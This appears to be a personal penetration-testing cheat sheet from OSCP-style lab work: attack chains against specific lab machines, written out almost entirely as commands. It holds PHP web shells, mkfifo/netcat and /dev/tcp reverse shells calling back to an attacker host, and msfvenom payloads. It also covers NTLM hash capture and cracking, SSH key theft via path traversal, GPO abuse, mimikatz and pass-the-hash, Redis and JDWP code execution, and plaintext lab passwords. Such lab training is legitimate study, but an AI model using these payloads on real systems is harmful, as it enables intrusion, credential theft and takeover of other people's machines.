**Step 4: Create URI file (@hax.url)**
	printf '[InternetShortcut]\nURL=anything\nWorkingDirectory=anything\nIconFile=\\\\$kali\\%%USERNAME%%.icon\nIconIndex=1' > @hax.url

**Step 5: Start Responder listener**
	sudo responder -I tun0 -v

**Step 6: Upload @hax.url to writable share**
	smbclient -N //$target/DocumentsShare
	smb: \> put @hax.url
	smb: \> quit

**Step 7: Wait for NTLMv2 hash capture (Responder)**
	# Responder catches: VAULT\anirudh NTLMv2 hash
	# Save hash to hash.txt

**Step 8: Crack NTLMv2 hash (john)**
	john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
	# Result: SecureHM (anirudh)

**Step 8 (alt): hashcat crack NTLMv2**
	hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt

**Step 9: Login via evil-winrm**
	evil-winrm -i $target -u anirudh -p 'SecureHM'

**Step 10: Reconnect with PowerView script loaded**
	cp /usr/share/windows-resources/powersploit/Recon/PowerView.ps1 .
	evil-winrm -i $target -u anirudh -p 'SecureHM' -s .

**Step 11: Load PowerView + enumerate GPOs**
	PowerView.ps1
	Get-NetGPO
	# Find GPO with write access for current user

**Step 12: Find GPO write permissions (PowerView)**
	Get-NetGPO | %{Get-ObjectAcl -ResolveGUIDs -Name $_.Name} | ? {$_.ActiveDirectoryRights -match 'WriteProperty|GenericAll|GenericWrite|WriteDacl'}

**Step 13: Download SharpGPOAbuse**
	# https://github.com/FSecureLABS/SharpGPOAbuse
	# Pre-compiled: https://github.com/r3motecontrol/Ghostpack-CompiledBinaries

**Step 14: Upload SharpGPOAbuse via evil-winrm**
	upload SharpGPOAbuse.exe

**Step 15: Add current user as local admin via GPO**
	.\SharpGPOAbuse.exe --AddLocalAdmin --UserAccount anirudh --GPOName 'Default Domain Policy'

**Step 16: Force GPO update**
	gpupdate /force

**Step 17: Confirm local admin**
	net localgroup administrators
	# anirudh should appear

**Step 18: Grab proof**
	type C:\Users\Administrator\Desktop\proof.txt

### Wombo (PG) — Redis RCE via redis-rogue-server (Port 6379)

**Step 1: Full TCP port scan**
	sudo nmap -p- $target
	# Open: 22, 53, 80, 6379 (redis), 8080, 27017 (mongod)

**Step 2: Aggressive scan on Redis port**
	sudo nmap -p 6379 -sV -A $target
	# Expect: Redis key-value store 5.0.9

**Step 3: Clone redis-rogue-server**
	git clone https://github.com/n0b0dyCN/redis-rogue-server.git
	cd redis-rogue-server

**Step 4: Verify repo files**
	ls
	# Expect: exp.so  LICENSE  README.md  RedisModulesSDK  redis-rogue-server.py

**Step 5: Run exploit — interactive shell mode**
	python3 redis-rogue-server.py --rhost $target --rport 6379 --lhost $kali --lport 6379
	# When prompted: type 'i' for interactive shell

**Step 5 (alt): Reverse shell mode**
	python3 redis-rogue-server.py --rhost $target --rport 6379 --lhost $kali --lport 6379
	# When prompted: type 'r' for reverse shell

**Step 6: Confirm root**
	id
	whoami
	# uid=0(root) gid=0(root) groups=0(root)

**Step 7: Grab proof**
	cat /root/proof.txt

**redis-rogue-server GitHub**
	# https://github.com/n0b0dyCN/redis-rogue-server

### CVE-2024-55415 — Voyager v1.7.0 Arbitrary File Read → SSH Key Theft

**nmap scan (Laravel on 8000)**
	nmap $target -A

**gobuster to find /admin**
	gobuster dir -u http://$target:8000 -w /usr/share/wordlists/dirb/common.txt -t 30

**login with default creds**
	# Navigate to http://$target:8000/admin
	# Email: admin@admin.com | Password: password

**navigate to Compass tool**
	# http://$target:8000/admin/compass

**base64 encode target file path**
	echo -n '/root/.ssh/id_rsa' | base64
	# Output: L3Jvb3QvLnNzaC9pZF9yc2E=

**base64 encode /etc/passwd**
	echo -n '/etc/passwd' | base64
	# Output: L2V0Yy9wYXNzd2Q=

**base64 encode /etc/shadow**
	echo -n '/etc/shadow' | base64
	# Output: L2V0Yy9zaGFkb3c=

**exploit: download id\_rsa via path traversal**
	curl -s 'http://$target:8000/admin/compass?download=L3Jvb3QvLnNzaC9pZF9yc2E=' -o id_rsa
	# Must be authenticated — use session cookie if needed

**exploit: download arbitrary file (curl with session)**
	curl -s -b 'laravel_session=SESSIONCOOKIE' 'http://$target:8000/admin/compass?download=L2V0Yy9wYXNzd2Q='

**fix key permissions + SSH in as root**
	chmod 600 id_rsa && ssh -i id_rsa root@$target

**grab proof**
	cat /root/proof.txt

### Voyager CMS (Laravel) — JPEG Magic Bytes File Upload RCE

**searchsploit Voyager**
	searchsploit "Voyager v1.7"

**create JPEG magic bytes PHP shell (zsh fix — use double quotes)**
	echo -e "\xff\xd8\xff\xe0<?php system(\$_GET['cmd']); ?>" > shell.php

**create JPEG magic bytes PHP shell (bash)**
	echo -e '\xff\xd8\xff\xe0<?php system($_GET["cmd"]); ?>' > shell.php

**verify file created**
	ls

**upload shell.php via Voyager Media Manager (Admin Panel)**
	# Login → Voyager Admin → Media → Upload shell.php
	# File is saved to /storage/app/public/

**test shell via storage URL**
	curl -s 'http://$target:8000/storage/shell.php?cmd=id'

**confirm RCE (root)**
	curl -s 'http://192.168.67.81:8000/storage/shell.php?cmd=id'
	# uid=0(root) gid=0(root) groups=0(root)

**start listener (Kali)**
	nc -lvnp 4444

**mkfifo reverse shell via web shell**
	curl -s 'http://$target:8000/storage/shell.php?cmd=rm+/tmp/f;mkfifo+/tmp/f;cat+/tmp/f|/bin/sh+-i+2>%261|nc+$kali+4444>/tmp/f'

**grab proof after shell**
	cat /root/proof.txt

### File Upload RCE (Codo / Katana)

**dirsearch to find upload paths**
	dirsearch -u http://$target

**check README.md for CMS version**
	curl http://$target/README.md

**CodoForum upload payload path**
	http://$target/sites/default/assets/img/attachments/payload.php

**Katana dirsearch on alt port**
	dirsearch -u http://$target:8088

**access uploaded shell (Katana)**
	curl http://$target:8088/upload.php

**PHP reverse shell (revshells.com)**
	# Generate at: https://www.revshells.com
	# Upload as payload.php, navigate to uploaded path

**Python2 SUID privesc (Katana)**
	sudo python2 -c 'import os; os.system("/bin/bash")'

**grep creds in web config (Codo)**
	find /var/www/html -name '*.php' | xargs grep -i 'pass' 2>/dev/null

**su to root with found creds**
	su root
	# try: FatPanda123 or found password

### 192.168.52.145 (OSCP Lab A) — RemoteMouse RCE (EDB-50972, port 1978) → PuTTY Saved Session PrivEsc

**Step 1: Nmap scan**
	nmap -sC -sV -p- 192.168.52.145
	# Open: 21/tcp FTP (anon allowed), 80/tcp IIS 10.0 (Samuel's Personal Site)
	#        135/139/445/tcp SMB, 1978/tcp RemoteMouse, 3389/tcp RDP

**Step 2: FTP anonymous login**
	ftp 192.168.52.145
	# user: anonymous | pass: (blank or email)
	# Note: directory listing times out — try passive mode
	passive
	ls

**Step 3: Download RemoteMouse exploit (EDB-50972)**
	wget https://www.exploit-db.com/download/50972 -O exploit.py
	# RemoteMouse 3.008 - Unauthenticated RCE

**Step 4: Generate reverse shell payload**
	msfvenom -p windows/x64/shell_reverse_tcp LHOST=$kali LPORT=4444 -f exe -o shell.exe

**Step 5: Host payload**
	python3 -m http.server 80

**Step 6: Start listener**
	nc -lvnp 4444

**Step 7: Run exploit**
	python3 exploit.py 192.168.52.145 $kali shell.exe
	# Exploit hits port 1978 (RemoteMouse), downloads + executes shell.exe

**Step 8: PrivEsc — query PuTTY saved sessions**
	reg query HKCU\Software\SimonTatham\PuTTY\Sessions /t REG_SZ /s
	# Look for: -pw '<password>' <user>@<ip>

**Step 9: Extract creds from PuTTY session output**
	# Found in output:
	# HKCU\Software\SimonTatham\PuTTY\Sessions
	# zachary  REG_SZ  "&('C:\Program Files\PuTTY\plink.exe') -pw 'Th3R@tC@tch3r' zachary@10.51.21.12 'df -h'"
	# Creds: zachary:Th3R@tC@tch3r

**Step 10: RDP as zachary (admin user)**
	xfreerdp3 /v:192.168.52.145 /u:zachary /p:'Th3R@tC@tch3r'
	# zachary has local admin access

**Step 11: Grab proof**
	type C:\Users\Administrator\Desktop\proof.txt
	# or: type C:\Users\zachary\Desktop\proof.txt

**EDB-50972 reference**
	# https://www.exploit-db.com/exploits/50972
	# RemoteMouse 3.008 — Unauthenticated RCE via port 1978

### 192.168.54.155 — Mobile Mouse 3.6.0.4 RCE (EDB-51010 / MSF) → PrivEsc

**Step 1: Nmap scan — identify port 9099**
	nmap -sC -sV -p- $target
	# Focus on port 9099: Mobile Mouse service (Windows)

**Step 2: searchsploit Mobile Mouse**
	searchsploit 'mobile mouse'
	# EDB-51010: Mobile Mouse 3.6.0.4 - Remote Code Execution (RCE)

**Step 3: Mirror manual exploit**
	searchsploit -m 51010
	# Edit LHOST / file as needed

**Step 4a: Manual exploit — generate reverse shell payload**
	msfvenom -p windows/x64/shell_reverse_tcp LHOST=$kali LPORT=443 -f exe -o shell.exe

**Step 4b: Host payload on port 8080**
	python3 -m http.server 8080

**Step 4c: Start rlwrap listener**
	rlwrap nc -lvnp 443
	# NOTE: use rlwrap for a better interactive shell on Windows

**Step 4d: Run manual Mobile Mouse exploit**
	python3 51010.py --target $target --file shell.exe --lhost $kali
	# Exploit connects to port 9099, downloads shell.exe via curl, executes it

**Step 5 (alt): Metasploit module**
	msfconsole
	use exploit/windows/misc/mobile_mouse_rce
	set rhosts $target
	set lhost $kali
	run

**Step 6: Grab local.txt after initial shell**
	type C:\Users\<user>\Desktop\local.txt
	# Or search: dir /s /b local.txt 2>nul

**Step 7: PrivEsc — situational awareness**
	whoami /priv
	whoami /groups
	systeminfo
	# Check for: SeImpersonatePrivilege, SeAssignPrimaryTokenPrivilege

**Step 8: PrivEsc via GodPotato (SeImpersonatePrivilege)**
	certutil -urlcache -f http://$kali/GodPotato-NET4.exe C:\Windows\Temp\gp.exe
	rlwrap nc -lvnp 4444
	C:\Windows\Temp\gp.exe -cmd "C:\Windows\Temp\nc.exe $kali 4444 -e cmd.exe"

**Step 8 (alt): PrivEsc via PrintSpoofer**
	certutil -urlcache -f http://$kali/PrintSpoofer64.exe C:\Windows\Temp\ps.exe
	C:\Windows\Temp\ps.exe -i -c cmd
	# Spawns SYSTEM shell

**Step 9: Grab proof.txt**
	type C:\Users\Administrator\Desktop\proof.txt

**EDB-51010 reference**
	# https://www.exploit-db.com/exploits/51010
	# Mobile Mouse 3.6.0.4 RCE via port 9099 — downloads + executes arbitrary file via curl

### 192.168.54.157 — FTP Anon Backup → Usermin RCE (EDB-50234)

**Step 1: Nmap full scan**
	nmap -sC -sV -p- $target
	# Open: 21/tcp FTP (vsftpd 3.0.5 - anon allowed, /backup dir)
	#        22/tcp SSH
	#        80/tcp Apache2 Ubuntu
	#        20000/tcp Usermin (SSL cert: Usermin Webserver on oscp)

**Step 2: FTP anonymous login + download backup**
	ftp $target
	# user: anonymous | pass: anonymous
	# Navigate /backup directory
	ls -la
	mget *
	bye

**Step 3: exiftool on backup files to extract usernames**
	exiftool -a * | grep -i 'author\|creator\|owner\|user'
	# Note any usernames found in document metadata

**Step 4: Try username:username on Usermin (port 20000)**
	# Navigate to: https://$target:20000
	# Try found_username:found_username
	# Or check backup files for plaintext creds

**Step 5: searchsploit Usermin RCE**
	searchsploit usermin
	# EDB-50234: Usermin 1.820 - RCE (Authenticated) — GnuPG secret.cgi injection

**Step 6: Mirror + run Usermin RCE exploit**
	searchsploit -m 50234
	nc -lvnp 1337
	# Run exploit (default listens on 0.0.0.0:1337):
	python3 50234.py -u $target -l <username> -p <password>

**Step 6 (manual): Usermin GnuPG injection via curl**
	# Authenticate to Usermin, then POST to /gnupg/secret.cgi:
	curl -sk -b 'SESSION_COOKIE' -X POST https://$target:20000/gnupg/secret.cgi \
	  --data-urlencode 'name=";rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc $kali 4444 >/tmp/f;echo "' \
	  --data 'email=test@test.com'

**Step 7: Stabilize shell**
	python3 -c 'import pty;pty.spawn("/bin/bash")'
	export TERM=xterm

**Step 8: PrivEsc enumeration**
	sudo -l
	find / -perm -4000 -type f 2>/dev/null
	cat /etc/crontab
	id && whoami

**Step 9: Grab local.txt + proof.txt**
	find / -name 'local.txt' 2>/dev/null | xargs cat
	cat /root/proof.txt

**EDB-50234 reference**
	# https://www.exploit-db.com/exploits/50234
	# Usermin 1.820 RCE via GnuPG name field injection in /gnupg/secret.cgi

### Access Box (AD — PHP Upload + Kerberos)

**dirsearch Windows/PHP target**
	dirsearch -u http://$target -e php,aspx,jsp,html,js

**upload PHP webshell to /uploads/**
	# Upload wwwolf-php-webshell or minimal shell
	# curl http://$target/uploads/shell.php?cmd=whoami

**check /uploads/ listing**
	curl http://$target/uploads/

**AD quick wins on port 88/389**
	kerbrute userenum --dc $target -d access.offsec usernames.txt

**AS-REP roast discovered users**
	impacket-GetNPUsers access.offsec/ -usersfile users.txt -dc-ip $target -no-pass

**crack AS-REP hash**
	hashcat -m 18200 hash.txt /usr/share/wordlists/rockyou.txt

**bloodhound after initial access**
	.\SharpHound.exe -c All
	# Transfer zip → upload to BloodHound UI

## Boot-to-Root Extras

### WebDAV Exploitation

**nmap WebDAV check**
	nmap -p 80,443 --script http-webdav-scan $target

**cadaver connect**
	cadaver http://$target

**davtest check writable**
	davtest -url http://$target

**upload ASPX shell via cadaver**
	cadaver http://$target
	dav:/> put /usr/share/webshells/aspx/cmdasp.aspx cmdasp.aspx

**upload msfvenom exe via cadaver**
	msfvenom -p windows/shell_reverse_tcp LHOST=$kali LPORT=445 -f exe -o shell.exe && cadaver http://$target
	dav:/> put shell.exe

**execute via WebDAV shell**
	curl http://$target/cmdasp.aspx?cmd=whoami

### Directory Traversal — SSH Key Theft

**basic traversal test**
	curl 'http://$target:8080/WEBACCOUNT.CGI?OkBtn=++Ok++&RESULTPAGE=..%2F..%2F..%2F..%2FWindows%2Fsystem.ini&USEREDIRECT=1'

**steal id\_rsa via traversal (Windows)**
	curl 'http://$target:8080/WEBACCOUNT.CGI?OkBtn=++Ok++&RESULTPAGE=..%2F..%2F..%2F..%2FUsers%2Fviewer%2F%2Essh%2Fid_rsa' > id_rsa && chmod 600 id_rsa

**steal id\_rsa via LFI (Linux)**
	curl 'http://$target/index.php?page=../../../../home/user/.ssh/id_rsa'

**SSH login with stolen key**
	ssh -i id_rsa viewer@$target

**searchsploit traversal (DVR/camera)**
	searchsploit 'directory traversal' | grep -i 'dvr\|camera\|surveillance'

### XAMPP / RFI Exploitation

**dirb on non-standard port**
	dirb http://$target:8080

**test RFI via page param**
	curl 'http://$target:8080/site/index.php?page=http://$kali/test.php'

**verify RFI with nc listener**
	sudo nc -lvvp 80  # listen for incoming HTTP from target

**host PHP shell for RFI**
	echo '<?php system("bash -c \"bash -i >& /dev/tcp/$kali/4444 0>&1\""); ?>' > shell.php && python3 -m http.server 80

**Monstra CMS default login**
	# try admin:admin or admin:<machine_name> at /admin/index.php

### Local Credential Search (Linux)

**grep password /var/www**
	grep -Ri password /var/www

**grep all config files**
	grep -Ri 'password\|api\|key\|secret' /var/www --include='*.php' --include='*.conf'

**find .env files**
	find / -name '.env' 2>/dev/null | xargs cat

**crack .htpasswd (john)**
	john .htpasswd --wordlist=/usr/share/wordlists/rockyou.txt

**password.txt in home dirs**
	find /home -name 'password*' -o -name 'passwd*' 2>/dev/null | xargs cat

### APT Cronjob PrivEsc

**check apt cron**
	cat /etc/crontab | grep apt

**check writable apt.conf.d**
	ls -la /etc/apt/apt.conf.d

**inject reverse shell via apt hook**
	echo 'APT::Update::Pre-Invoke {"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc $kali 4444 >/tmp/f"};' > /etc/apt/apt.conf.d/pwn

### LD\_LIBRARY\_PATH Shared Object Hijack

**check crontab LD\_LIBRARY\_PATH**
	cat /etc/crontab | grep LD_LIBRARY_PATH

**ldd binary for missing .so**
	ldd /usr/bin/log-sweeper  # look for 'not found'

**check writable dirs in path**
	ls -la /usr/local/lib/dev  # should be world-writable

**generate malicious .so**
	msfvenom -p linux/x64/shell_reverse_tcp -f elf-so -o utils.so LHOST=$kali LPORT=4444

**deploy via FTP then copy**
	ftp $target  # put utils.so to /pub
	cp /var/ftp/pub/utils.so /usr/local/lib/dev/utils.so

## AD Attack Extras

### NTLM Capture (Responder)

**start Responder**
	sudo responder -I tun0 -v

**URI file attack (writable share)**
	printf '[InternetShortcut]\nURL=anything\nWorkingDirectory=anything\nIconFile=\\\\$kali\\%%USERNAME%%.icon\nIconIndex=1' > @hax.url && smbclient \\\\$target\\Share -N -c 'put @hax.url'

**crack NTLMv2 (john)**
	john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt

**hashcat NTLMv2**
	hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt

**relay hash (no signing)**
	impacket-ntlmrelayx -tf targets.txt -smb2support

### GPO Abuse

**list GPOs (PowerView)**
	Get-NetGPO | select displayname,gpcfilesyspath

**find writable GPOs**
	Get-NetGPO | %{Get-ObjectAcl -ResolveGUIDs -Name $_.Name} | ? {$_.ActiveDirectoryRights -match 'WriteProperty|GenericAll|GenericWrite'}

**SharpGPOAbuse add local admin**
	.\SharpGPOAbuse.exe --AddLocalAdmin --UserAccount $user --GPOName 'VulnGPO'

**SharpGPOAbuse add sched task**
	.\SharpGPOAbuse.exe --AddComputerTask --TaskName 'Update' --Author 'NT AUTHORITY\SYSTEM' --Command 'cmd.exe' --Arguments '/c nc.exe $kali 4444 -e cmd.exe' --GPOName 'VulnGPO'

**force GPO update**
	gpupdate /force

### LAPS / LDAP Password Leak

**ldapsearch full dump (anonymous)**
	ldapsearch -v -x -b 'DC=domain,DC=local' -H ldap://$target '(objectclass=*)'

**ldapsearch user descriptions**
	ldapsearch -v -x -b 'DC=domain,DC=local' -H ldap://$target '(objectclass=user)' description

**ldapsearch LAPS password**
	ldapsearch -v -x -D user@DOMAIN.LOCAL -w password -b 'DC=domain,DC=local' -h $target '(ms-MCS-AdmPwd=*)' ms-MCS-AdmPwd

**PowerShell LAPS password**
	Get-ADComputer -Filter * -Properties ms-Mcs-AdmPwd | Where-Object { $_.'ms-Mcs-AdmPwd' -ne $null } | Select Name, 'ms-Mcs-AdmPwd'

**check LAPS installed**
	dir 'C:\Program Files\LAPS'

### SeManageVolumePrivilege

**check privilege**
	whoami /priv | findstr SeManageVolume

**exploit**
	certutil -urlcache -f http://$kali/SeManageVolumeExploit.exe SeManageVolumeExploit.exe && .\SeManageVolumeExploit.exe

**check utilman.exe perms after exploit**
	icacls C:\Windows\System32\utilman.exe

### Targeted Kerberoast

**targetedKerberoast**
	python3 targetedKerberoast.py -v -d $domain -u $user -p $pass --dc-ip $dc

**Rubeus kerberoast (on target)**
	.\Rubeus.exe kerberoast /nowrap

**crack TGS (hashcat)**
	hashcat -m 13100 hash.txt /usr/share/wordlists/rockyou.txt

**seasonal password spray**
	crackmapexec smb $target -u users.txt -p 'Summer2024' 'Winter2024' 'Spring2024' --continue-on-success

### MSSQL AD Impersonation

**mssqlclient with AD creds**
	impacket-mssqlclient $domain/$user:$pass@$target -windows-auth

**EXECUTE AS LOGIN**
	EXECUTE AS LOGIN='sa'; SELECT SYSTEM_USER;

**switch database**
	use hrappdb; SELECT * FROM INFORMATION_SCHEMA.TABLES;

**dump credentials table**
	SELECT * FROM sysauth;

**enable xp\_cmdshell after impersonation**
	EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;

## Redis Exploitation

### Module Upload via FTP

**FTP anonymous upload**
	ftp $target
	anonymous:anonymous
	passive
	cd pub
	put module.so
	bye

**load module via telnet**
	telnet $target 6379
	MODULE LOAD /var/ftp/pub/module.so

**exec command via module**
	system.exec "id"

**reverse shell via module**
	system.rev kali 6379

**listener**
	nc -lnvp 6379

### redis-cli Commands

**load module**
	redis-cli MODULE LOAD /path/to/your/system.so

**list modules**
	redis-cli MODULE LIST

**exec ls**
	redis-cli system.exec "ls -la /tmp"

**reverse shell**
	redis-cli system.rev <YOUR_IP> <YOUR_PORT>

### Cron + Shared Object Priv Esc

**check crontab**
	cat /etc/crontab
	ldd /usr/bin/log-sweeper

**generate malicious .so**
	msfvenom -p linux/x64/shell_reverse_tcp -f elf-so -o utils.so LHOST=kali LPORT=6379

**compile utils.c**
	gcc -shared -o utils.so -fPIC utils.c

**copy payload to lib path**
	cp /var/ftp/pub/utils.so /usr/local/lib/dev/utils.so

**bash -p for root**
	ls -la /bin/bash
	bash -p

## Extra Commands

### SNMP Credential Extraction

**snmpwalk extend objects**
	snmpwalk -v2c -c public $target 1.3.6.1.4.1.8072.1.3.2

**snmpwalk NET-SNMP extend MIB**
	snmpwalk -v2c -c public $target NET-SNMP-EXTEND-MIB::nsExtendObjects

**snmpwalk dump + grep creds**
	snmpwalk -v2c -c public $target > snmpwalk.txt && grep -Ei 'pass|user|admin|cred' snmpwalk.txt

**snmpwalk grep password inline**
	snmpwalk -v2c -c public $target | grep -i pass

### Git Repo Exposure

**check exposed .git**
	curl -s http://$target/.git/HEAD

**install + run git-dumper**
	pipx install git-dumper
	git-dumper http://$target/.git/ dump

**check git history**
	cd dump && git diff-tree -p HEAD

**grep creds from repo**
	grep -Ri 'password\|secret\|admin\|connection' dump/

### exiftool Metadata Recon

**exiftool on FTP files**
	exiftool -a *.pdf *.docx | grep -i 'author\|creator'

**extract usernames from Author field**
	exiftool -a *.pdf | grep Author | awk '{print $NF}' | sort -u

**try username as password**
	# Try found Author names as SSH/FTP passwords (e.g. cassie:cassie)

### SQLite / XAMPP / App Credential Dump

**download sqlite db from web**
	wget http://$target:8000/partner/db && sqlite3 db

**sqlite3 list tables + dump**
	.tables
	SELECT * FROM users;
	.dump

**XAMPP passwords.txt**
	type C:\xampp\passwords.txt

**MySQL .ibd binary file creds**
	strings C:\xampp\mysql\data\<db>\<table>.ibd | grep -A2 'admin\|pass'

**strings on suspicious .exe**
	strings admintool.exe | grep -i pass
	Select-String -Path admintool.exe -Pattern 'pass'

**PowerShell history file**
	type C:\Users\<user>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

**zip2john + john crack**
	zip2john archive.zip > hashes.txt && john hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt

**SCP download from target**
	scp user@$target:/opt/backup/archive.zip .

### PuTTY Saved Session Credentials

**query PuTTY sessions registry**
	reg query HKCU\Software\SimonTatham\PuTTY\Sessions /t REG_SZ /s

**grep -pw flag for passwords**
	reg query HKCU\Software\SimonTatham\PuTTY\Sessions /t REG_SZ /s | findstr /i 'pw\|pass'

**use found creds RDP**
	xfreerdp3 /v:$target /u:<user> /p:<found_pass>

### Service Binary Path Hijack (Windows)

**find writable service paths**
	wmic service get name,displayname,pathname | findstr /v System32

**sc config binpath attack**
	certutil -urlcache -split -f http://$kali/nc.exe C:\Windows\Temp\nc.exe
	sc config <ServiceName> binpath="C:\Windows\Temp\nc.exe -e cmd.exe $kali 443"
	net stop <ServiceName> && net start <ServiceName>

### windows.old / Hash Reuse

**check windows.old**
	dir C:\windows.old
	findstr /si password C:\windows.old\*.*

**secretsdump with local admin hash**
	impacket-secretsdump WORKGROUP/Administrator@$target -hashes <lmhash>:<ntlmhash>

**evil-winrm PTH from found hash**
	evil-winrm -i $target -u <user> -H <ntlm_hash>

**smbexec PTH**
	impacket-smbexec <domain>/<user>@$target -hashes :<ntlm_hash>

### Ligolo-ng Pivoting

**start proxy on kali (root)**
	sudo ligolo-proxy -selfcert

**download + run agent on victim**
	certutil -urlcache -split -f http://$kali/agent.exe agent.exe
	.\agent.exe -connect $kali:11601 -ignore-cert

**setup tunnel in ligolo console**
	session
	autoroute
	select all
	yes

**verify arch before download**
	echo %PROCESSOR_ARCHITECTURE%
	systeminfo | findstr /B /C:"System Type"

### User Lab C — AD Machine (user → Hash Dump → PTH)

**Given creds**
	# user: user
	# pass: password

**Step 1: Validate creds — SMB / WinRM**
	nxc smb $target -u user -p 'password'
	nxc winrm $target -u user -p 'password'
	# Look for: (Pwn3d!) on WinRM

**Step 2: evil-winrm initial access (port 5985)**
	evil-winrm -i $target -u user -p 'password'

**Step 3: Situational awareness**
	whoami /priv
	whoami /groups
	net user user /domain
	net group 'Domain Admins' /domain
	ipconfig /all

**Step 4: Enumerate shares + web (IIS port 8000)**
	nxc smb $target -u user -p 'password' --shares
	# Also browse: http://$target:8000 — IIS 10.0

**Step 5: Upload + run SharpHound**
	# Upload via evil-winrm:
	upload SharpHound.exe
	.\SharpHound.exe -c All --outputdirectory C:\Users\user\Documents\

**Step 6: Dump SAM / SYSTEM hives**
	reg save HKLM\SAM C:\Windows\Temp\sam.bak
	reg save HKLM\SYSTEM C:\Windows\Temp\system.bak
	download sam.bak
	download system.bak

**Step 7: secretsdump locally**
	impacket-secretsdump -sam sam.bak -system system.bak LOCAL
	# Extract NTLM hashes for local accounts

**Step 8: secretsdump remotely (once you have admin hash)**
	impacket-secretsdump user:'password'@$target
	# or with found hash:
	impacket-secretsdump -hashes :<NTLM_HASH> Administrator@$target

**Step 9: Upload mimikatz + dump logon passwords**
	upload mimikatz.exe
	.\mimikatz.exe
	privilege::debug
	sekurlsa::logonpasswords
	# Look for cached domain admin credentials

**Step 10: Pass-the-Hash to DC**
	# With found admin hash:
	evil-winrm -i $dc -u Administrator -H '<NTLM_HASH>'
	# or:
	impacket-psexec -hashes :<NTLM_HASH> Administrator@$dc

**Step 11: Grab proof on DC**
	whoami; hostname; ipconfig
	type C:\Users\Administrator\Desktop\proof.txt

**Note**
	# Lab notes: 'works but lab is broken — same thing as the first AD box'
	# Follow same chain as OSCP Challenge Lab B AD steps (MS01→DC01)

### User Lab B — SNMP→SSH→PATH Hijack

**TCP + UDP nmap scan**
	nmap -sC -sV -p- 192.168.158.149
	sudo nmap -F -sU -sV 192.168.158.149
	# Found: 161/udp SNMPv1, 21/tcp vsftpd, 22/tcp SSH, 80/tcp Apache

**SNMP bulk walk (snmpwalk fails — use snmpbulkwalk)**
	snmpbulkwalk -c public -v2c 192.168.158.149 .
	# Reveals usernames: john, kiero

**hydra username reuse attack on FTP**
	hydra -L usernames.txt -P usernames.txt ftp://192.168.158.149
	# Found: kiero:kiero

**FTP — download id\_rsa SSH key**
	ftp 192.168.158.149
	# Login: kiero:kiero
	get id_rsa
	bye

**SSH login as john with stolen key**
	chmod 600 id_rsa
	ssh -i id_rsa john@192.168.158.149
	# local.txt in /home/john/

**linpeas — find SUID binary RESET\_PASSWD**
	wget http://<KALI_IP>/linpeas.sh && chmod +x linpeas.sh && ./linpeas.sh
	# Finds: /home/john/RESET_PASSWD with SUID bit

**PATH hijack via malicious chpasswd**
	echo '#!/bin/bash' > /tmp/chpasswd
	echo 'bash -i >& /dev/tcp/<KALI_IP>/4444 0>&1' >> /tmp/chpasswd
	chmod +x /tmp/chpasswd
	export PATH=/tmp:$PATH
	./RESET_PASSWD
	# SUID binary calls chpasswd without full path → root shell

### User Lab B — Text4Shell→JDWP Root

**nmap scan**
	nmap -sC -sV -p- 192.168.158.150
	# Found: 22/tcp SSH, 8080/tcp Apache Tomcat, 8000/tcp JDWP (local only)

**Text4Shell exploit (CVE-2022-42889)**
	# Target Tomcat on :8080 — Apache Commons Text RCE
	# Payload: ${script:javascript:java.lang.Runtime.getRuntime().exec('id')}
	# searchsploit text4shell  or use exploit PoC

**JDWP local port forward (after foothold)**
	ssh -L 8000:127.0.0.1:8000 user@192.168.158.150
	# JDWP only listens locally — forward to Kali

**JDWP RCE as root (jdwp-shellifier)**
	python3 jdwp-shellifier.py -t 127.0.0.1 -p 8000 --cmd 'bash -i >& /dev/tcp/<KALI_IP>/4444 0>&1'
	# JDWP runs as root → root shell
	# Tool: https://github.com/IOActive/jdwp-shellifier

### User Lab B — FreeSWITCH→GodPotato

**nmap scan**
	nmap -sC -sV -p- 192.168.158.151
	# Found: 80/tcp IIS 10.0, 3389/tcp RDP, 8021/tcp FreeSWITCH mod_event_socket

**FreeSWITCH connect (default password: ClueCon)**
	nc 192.168.158.151 8021
	auth ClueCon
	api system whoami

**FreeSWITCH RCE via event socket**
	api system cmd /c whoami
	# or download + exec reverse shell:
	api system powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://<KALI_IP>/shell.ps1')"

**GodPotato privesc (SeImpersonatePrivilege)**
	.\GodPotato-NET4.exe -cmd "cmd /c whoami"
	.\GodPotato-NET4.exe -cmd "C:\Windows\Temp\nc.exe -e cmd.exe <KALI_IP> 443"
	# GitHub: https://github.com/BeichenDream/GodPotato

**KiteService.exe binary replacement (alt privesc)**
	icacls C:\KiteService.exe
	# If writable:
	msfvenom -p windows/x64/shell_reverse_tcp LHOST=<KALI_IP> LPORT=443 -f exe -o KiteService.exe
	# Upload + restart service

### AD Lab — Full Chain Writeup

**setup folder structure + targets**
	touch hosts creds passes users notes
	mkdir -p public internal loot bloodhound files www random
	for i in $(cat publictargets); do mkdir -p public/$i && touch public/$i/$i-pwn-steps.txt && echo $i >> hosts; done
	for i in $(cat internaltargets); do mkdir -p internal/$i && touch internal/$i/$i-pwn-steps.txt && echo $i >> hosts; done

**parallel nmap + enum4linux-ng on all public targets**
	for i in $(cat publictargets); do
	  nmap -Pn -vv -n -sVC -p- -T5 --min-rate=5000 -oN public/$i/fullscan.txt $i &
	  enum4linux-ng -A $i -oJ public/$i/smbenum.json &
	done

**validate creds — SMB / RDP / WinRM (nxc)**
	nxc smb 192.168.149.95 -u user -p 'password'
	nxc rdp 192.168.149.95 -u user -p 'password'
	nxc winrm 192.168.149.95 -u user -p 'password'

**evil-winrm initial access**
	evil-winrm -i 192.168.149.95 -u user -p 'password'

**dump SAM + SYSTEM hives via evil-winrm**
	reg save HKLM\SAM C:\users\administrator\videos\sam
	reg save HKLM\SYSTEM C:\users\administrator\videos\system
	download sam
	download system

**secretsdump from local SAM/SYSTEM files**
	python3 ~/tools/impacket-0.12.0/examples/secretsdump.py -sam sam -system system LOCAL

